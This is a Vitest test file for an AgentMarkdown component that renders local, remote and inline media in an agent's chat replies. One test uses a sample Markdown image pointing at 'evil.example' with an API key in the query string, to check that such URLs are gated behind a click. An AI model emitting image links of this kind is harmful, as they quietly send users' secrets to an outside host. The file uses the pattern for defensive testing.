// @vitest-environment happy-dom
import { act, createElement } from "react";
import { createRoot } from "react-dom/client";
import { afterEach, expect, it, vi } from "vitest";
import { AgentMarkdown } from "./AgentMarkdown";
import { TranscriptSessionId } from "./TranscriptSessionId";
import { clearRemoteImageCache } from "../model/linkPreview";

const invokeMock = vi.fn();

const mediaFolder = "C:/Users/owner/Pictures/Chat captures";
const mediaFiles = new Set(["Ekran görüntüsü.png", "Demo clip.mp4", "Voice note.mp3"]);
const remoteRead = vi.hoisted(() => vi.fn());
const localPlatform = vi.hoisted(() => ({ windows: false }));
vi.mock("../../../platform/tauri/platform", async (importOriginal) => ({
  ...(await importOriginal<typeof import("../../../platform/tauri/platform")>()),
  get IS_WIN() {
    return localPlatform.windows;
  },
  get IS_LINUX() {
    return !localPlatform.windows;
  },
  IS_MAC: false,
}));
afterEach(() => {
  localPlatform.windows = false;
});
const transcriptImage = vi.hoisted(() => ({
  open: vi.fn(
    async (_file: string, _sessionId: string): Promise<{ url: string; lease: string }> => {
      throw new Error("Older Host");
    },
  ),
  release: vi.fn(async (_lease: string) => {}),
}));
vi.mock("../../connections/public/connections", async (importOriginal) => ({
  ...(await importOriginal<typeof import("../../connections/public/connections")>()),
  remoteMachineFor: async () => ({ id: "paired-machine" }),
  remoteSessionFor: (id: string) => (id === "tab" ? "host-session" : undefined),
  remoteRequest: remoteRead,
}));

vi.mock("@tauri-apps/api/core", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@tauri-apps/api/core")>()),
  convertFileSrc: (path: string) => `asset:${path}`,
  invoke: (...args: unknown[]) => invokeMock(...args),
}));
vi.mock("../../../platform/tauri/fs", async (importOriginal) => {
  const statFiles = async (paths: string[]) =>
    paths.map((path) => ({
      path,
      mtimeMs: path.startsWith("/repo/") || path.startsWith(`${mediaFolder}/`) ? 1 : null,
      isDir: path === mediaFolder,
    }));
  return {
    ...(await importOriginal<typeof import("../../../platform/tauri/fs")>()),
    readBinaryFile: async () => {
      throw new Error("Host rejected request: Path is outside this machine’s projects");
    },
    remoteTranscriptImageStreamUrl: transcriptImage.open,
    releaseRemoteMediaLease: transcriptImage.release,
    prepareLocalFile: async (path: string) => {
      if (mediaFiles.has(path.split("/").at(-1) ?? "") && !path.startsWith(`${mediaFolder}/`)) {
        throw new Error("Not a file");
      }
      return path;
    },
    statFiles,
    statFilesSettled: statFiles,
  };
});

it.each(["stream", "legacy"] as const)(
  "shows five connected Windows images inline via %s",
  async (mode) => {
    vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
    vi.stubGlobal("IntersectionObserver", undefined);
    const createUrl = vi.spyOn(URL, "createObjectURL").mockReturnValue("blob:remote-photo");
    const revokeUrl = vi.spyOn(URL, "revokeObjectURL").mockImplementation(() => {});
    const container = document.createElement("div");
    const root = createRoot(container);
    const files = Array.from(
      { length: 5 },
      (_, index) => `C:/Windows/Web/Wallpaper/img${index}.jpg`,
    );
    const streamBase = "http://127.0.0.1:44000/opaque/";
    transcriptImage.open.mockReset();
    transcriptImage.release.mockClear();
    remoteRead.mockClear();
    transcriptImage.open.mockImplementation(async (file) => {
      if (mode === "legacy") throw new Error("Older Host");
      return { url: streamBase + file.split("/").at(-1), lease: file };
    });
    remoteRead.mockResolvedValue({ data: "/9j/4A==", offset: 4, size: 4 });
    try {
      await act(async () =>
        root.render(
          createElement(
            TranscriptSessionId.Provider,
            { value: "tab" },
            createElement(AgentMarkdown, {
              text: files.map((file, index) => `[Photo ${index + 1}](${file})`).join("\n\n"),
              cwd: "remote://machine/C:/repo",
              localMedia: true,
            }),
          ),
        ),
      );
      expect(transcriptImage.open.mock.calls.map(([file]) => file).sort()).toEqual(
        files.map((file) => `remote://machine/${file}`),
      );
      if (mode === "stream") {
        expect(container.querySelectorAll(`img[src^="${streamBase}"]`)).toHaveLength(5);
        expect(remoteRead).not.toHaveBeenCalled();
        expect(createUrl).not.toHaveBeenCalled();
      } else {
        expect(container.querySelectorAll('img[src="blob:remote-photo"]')).toHaveLength(5);
        expect(remoteRead.mock.calls.map((call) => call[2].path).sort()).toEqual(files);
        expect(createUrl).toHaveBeenCalledTimes(5);
      }
    } finally {
      await act(async () => root.unmount());
      expect(transcriptImage.release).toHaveBeenCalledTimes(mode === "stream" ? 5 : 0);
      transcriptImage.open.mockReset();
      expect(revokeUrl).toHaveBeenCalledTimes(createUrl.mock.calls.length);
      vi.restoreAllMocks();
      vi.unstubAllGlobals();
    }
  },
);

it.each([
  ["Snapshot: `temp/showcase/square.png`", "img", "asset:/repo/temp/showcase/square.png"],
  ["Film: `temp/film/bycoda.mp4`", "video", "asset:/repo/temp/film/bycoda.mp4"],
  ["Music: `/repo/out/theme.mp3`", "audio", "asset:/repo/out/theme.mp3"],
] as const)("plays a media path written as code: %s", async (text, tag, src) => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.stubGlobal("IntersectionObserver", undefined);
  vi.spyOn(HTMLMediaElement.prototype, "pause").mockImplementation(() => {});
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  try {
    await act(async () =>
      root.render(createElement(AgentMarkdown, { text, cwd: "/repo", localMedia: true })),
    );
    await act(async () => {});
    expect(container.querySelector(tag)?.getAttribute("src")).toBe(src);
    // The path stays below the player for opening and its context actions.
    expect(container.querySelector("code")?.textContent).toContain(text.split("`")[1]);
  } finally {
    await act(async () => root.unmount());
    container.remove();
    vi.restoreAllMocks();
    vi.unstubAllGlobals();
  }
});

it("previews image, video and audio from a folder named once in the reply", async () => {
  localPlatform.windows = true;
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.stubGlobal("IntersectionObserver", undefined);
  vi.spyOn(HTMLMediaElement.prototype, "pause").mockImplementation(() => {});
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  const text = [
    "Files in `C:\\Users\\owner\\Pictures\\Chat captures`",
    "",
    "1. `Ekran görüntüsü.png`: screenshot",
    "2. [Video](Demo%20clip.mp4)",
    '3. <audio src="Voice note.mp3" controls></audio>',
  ].join("\n");
  try {
    await act(async () =>
      root.render(createElement(AgentMarkdown, { text, cwd: "G:/Projects/app", localMedia: true })),
    );
    expect(container.querySelector("img")?.getAttribute("src")).toBe(
      `asset:${mediaFolder}/Ekran görüntüsü.png`,
    );
    const firstItem = container.querySelector("li")!;
    const shelf = firstItem.querySelector("[data-inline-media-shelf]")!;
    expect(shelf.querySelector("img")?.getAttribute("src")).toBe(
      `asset:${mediaFolder}/Ekran görüntüsü.png`,
    );
    // Loading the image keeps the inline code label in the sentence and renders the preview in the shelf below.
    const img = shelf.querySelector("img")!;
    Object.defineProperties(img, { naturalWidth: { value: 640 }, naturalHeight: { value: 480 } });
    await act(async () => img.dispatchEvent(new Event("load")));
    expect(firstItem.querySelector("code")?.textContent).toBe("Ekran görüntüsü.png");
    expect(firstItem.textContent).toContain("Ekran görüntüsü.png: screenshot");
    expect(container.querySelector("video")?.getAttribute("src")).toBe(
      `asset:${mediaFolder}/Demo clip.mp4`,
    );
    expect(container.querySelector("audio")?.getAttribute("src")).toBe(
      `asset:${mediaFolder}/Voice note.mp3`,
    );
  } finally {
    await act(async () => root.unmount());
    container.remove();
    vi.restoreAllMocks();
    vi.unstubAllGlobals();
  }
});

it.each([
  ["![square](temp/showcase/square.png)", "asset:/repo/temp/showcase/square.png"],
  ["![fractal](G:/repo/out/fractal.jpg)", "asset:G:/repo/out/fractal.jpg"],
  ["![shot](/repo/out/shot.webp)", "asset:/repo/out/shot.webp"],
] as const)("shows a local Markdown image: %s", async (text, src) => {
  localPlatform.windows = src.startsWith("asset:G:/");
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.stubGlobal("IntersectionObserver", undefined);
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  try {
    await act(async () =>
      root.render(createElement(AgentMarkdown, { text, cwd: "/repo", localMedia: true })),
    );
    await act(async () => {});
    expect(container.querySelector("img")?.getAttribute("src")).toBe(src);
  } finally {
    await act(async () => root.unmount());
    container.remove();
    vi.unstubAllGlobals();
  }
});

it.each([
  ["![dot](data:image/png;base64,iVBORw0KGgo=)", "img", "data:image/png;base64,iVBORw0KGgo="],
  ['<video src="temp/clip.mp4" controls></video>', "video", "asset:/repo/temp/clip.mp4"],
  ['<audio src="temp/tone.mp3" controls></audio>', "audio", "asset:/repo/temp/tone.mp3"],
] as const)("shows media written as %s", async (text, tag, src) => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.stubGlobal("IntersectionObserver", undefined);
  vi.spyOn(HTMLMediaElement.prototype, "pause").mockImplementation(() => {});
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  try {
    await act(async () =>
      root.render(createElement(AgentMarkdown, { text, cwd: "/repo", localMedia: true })),
    );
    await act(async () => {});
    expect(container.querySelector(tag)?.getAttribute("src")).toBe(src);
  } finally {
    await act(async () => root.unmount());
    container.remove();
    vi.restoreAllMocks();
    vi.unstubAllGlobals();
  }
});

it("keeps an image it cannot show inline as a link to it", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const container = document.createElement("div");
  const root = createRoot(container);
  try {
    await act(async () =>
      root.render(
        createElement(AgentMarkdown, {
          text: "![logo](temp/logo.svg)",
          cwd: "/repo",
          localMedia: true,
        }),
      ),
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toContain("logo");
  } finally {
    await act(async () => root.unmount());
    vi.unstubAllGlobals();
  }
});

it("keeps a media path as code when local media is off", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const container = document.createElement("div");
  const root = createRoot(container);
  try {
    await act(async () =>
      root.render(createElement(AgentMarkdown, { text: "`temp/a.mp4`", cwd: "/repo" })),
    );
    expect(container.querySelector("video")).toBeNull();
    expect(container.querySelector("code")?.textContent).toContain("temp/a.mp4");
  } finally {
    await act(async () => root.unmount());
    vi.unstubAllGlobals();
  }
});

it("renders remote Markdown images inline via the native fetcher and falls back to a link on failure", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.stubGlobal("IntersectionObserver", undefined);
  clearRemoteImageCache();
  const pngBytes = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
  invokeMock.mockReset();
  invokeMock.mockImplementation(async (command: string, args: { url?: string }) => {
    if (command === "fetch_remote_image" && args?.url === "https://example.com/lake.png") {
      return pngBytes.buffer;
    }
    throw new Error("not found");
  });
  const createUrl = vi.spyOn(URL, "createObjectURL").mockReturnValue("blob:remote-lake");
  const revokeUrl = vi.spyOn(URL, "revokeObjectURL").mockImplementation(() => {});

  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  try {
    await act(async () =>
      root.render(
        createElement(AgentMarkdown, {
          text: [
            "![Dolomitler'de dağ gölü](https://example.com/lake.png)",
            "",
            "![Kırık görsel](https://example.com/missing.png)",
          ].join("\n"),
          cwd: "/repo",
          localMedia: true,
        }),
      ),
    );
    await act(async () => {});
    const img = container.querySelector('img[alt="Dolomitler\'de dağ gölü"]');
    expect(img?.getAttribute("src")).toBe("blob:remote-lake");
    expect(container.querySelector('img[alt="Kırık görsel"]')).toBeNull();
    expect(container.textContent).toContain("Kırık görsel");
    expect(createUrl).toHaveBeenCalledTimes(1);
    await act(async () => root.unmount());
    expect(revokeUrl).toHaveBeenCalledWith("blob:remote-lake");
  } finally {
    await act(async () => root.unmount());
    container.remove();
    clearRemoteImageCache();
    vi.restoreAllMocks();
    vi.unstubAllGlobals();
  }
});

it("gates suspicious remote image URLs behind an explicit click before fetching", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.stubGlobal("IntersectionObserver", undefined);
  clearRemoteImageCache();
  const pngBytes = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
  invokeMock.mockReset();
  invokeMock.mockResolvedValue(pngBytes.buffer);
  vi.spyOn(URL, "createObjectURL").mockReturnValue("blob:approved-image");
  vi.spyOn(URL, "revokeObjectURL").mockImplementation(() => {});

  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  try {
    await act(async () =>
      root.render(
        createElement(AgentMarkdown, {
          text: "![leak](https://evil.example/pixel.png?secret=my-api-key)",
          cwd: "/repo",
          localMedia: true,
        }),
      ),
    );
    await act(async () => {});
    expect(invokeMock).not.toHaveBeenCalled();
    const button = container.querySelector<HTMLButtonElement>(
      '[data-remote-image-gated="true"] button',
    );
    expect(button?.textContent).toContain("evil.example");
    await act(async () => button!.click());
    await act(async () => {});
    expect(invokeMock).toHaveBeenCalledWith("fetch_remote_image", {
      url: "https://evil.example/pixel.png?secret=my-api-key",
    });
    expect(container.querySelector('img[alt="leak"]')?.getAttribute("src")).toBe(
      "blob:approved-image",
    );
  } finally {
    await act(async () => root.unmount());
    container.remove();
    clearRemoteImageCache();
    vi.restoreAllMocks();
    vi.unstubAllGlobals();
  }
});

it("retries a remote image when streaming finishes after a not-yet-persisted refusal", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.stubGlobal("IntersectionObserver", undefined);
  const jpgBytes = new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0, 16, 0x4a, 0x46, 0x49, 0x46, 0, 1]);
  const jpgBase64 = btoa(String.fromCharCode(...jpgBytes));
  let persisted = false;
  remoteRead.mockReset();
  remoteRead.mockImplementation(async () => {
    if (!persisted) throw new Error("This file is not named in the conversation.");
    return { data: jpgBase64, offset: jpgBytes.length, size: jpgBytes.length };
  });
  const createUrl = vi.spyOn(URL, "createObjectURL").mockReturnValue("blob:remote-streamed");
  const revokeUrl = vi.spyOn(URL, "revokeObjectURL").mockImplementation(() => {});

  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  const markdown = [
    "![Mavi kıvrımlar](C:/Windows/Web/Wallpaper/Spotlight/img14.jpg)",
    "",
    "![Mor ışık halkası](C:/Windows/Web/Wallpaper/ThemeA/img20.jpg)",
  ].join("\n");
  try {
    await act(async () =>
      root.render(
        createElement(
          TranscriptSessionId.Provider,
          { value: "tab" },
          createElement(AgentMarkdown, {
            text: markdown,
            cwd: "remote://env-1/C:/repo",
            localMedia: true,
            streaming: true,
          }),
        ),
      ),
    );
    await act(async () => {});
    expect(container.querySelectorAll("[data-local-media] img")).toHaveLength(0);

    persisted = true;
    await act(async () =>
      root.render(
        createElement(
          TranscriptSessionId.Provider,
          { value: "tab" },
          createElement(AgentMarkdown, {
            text: markdown,
            cwd: "remote://env-1/C:/repo",
            localMedia: true,
            streaming: false,
          }),
        ),
      ),
    );
    await act(async () => {});
    expect(container.querySelector("[data-media-gallery]")).not.toBeNull();
    expect(container.querySelectorAll("[data-media-gallery-item]")).toHaveLength(2);
    expect(container.querySelectorAll("[data-local-media] img")).toHaveLength(2);
    expect(container.textContent).toContain("Mavi kıvrımlar");
    expect(container.textContent).toContain("Mor ışık halkası");
    expect(createUrl).toHaveBeenCalledTimes(2);
    await act(async () => root.unmount());
    expect(revokeUrl).toHaveBeenCalledWith("blob:remote-streamed");
  } finally {
    await act(async () => root.unmount());
    container.remove();
    vi.restoreAllMocks();
    vi.unstubAllGlobals();
  }
});
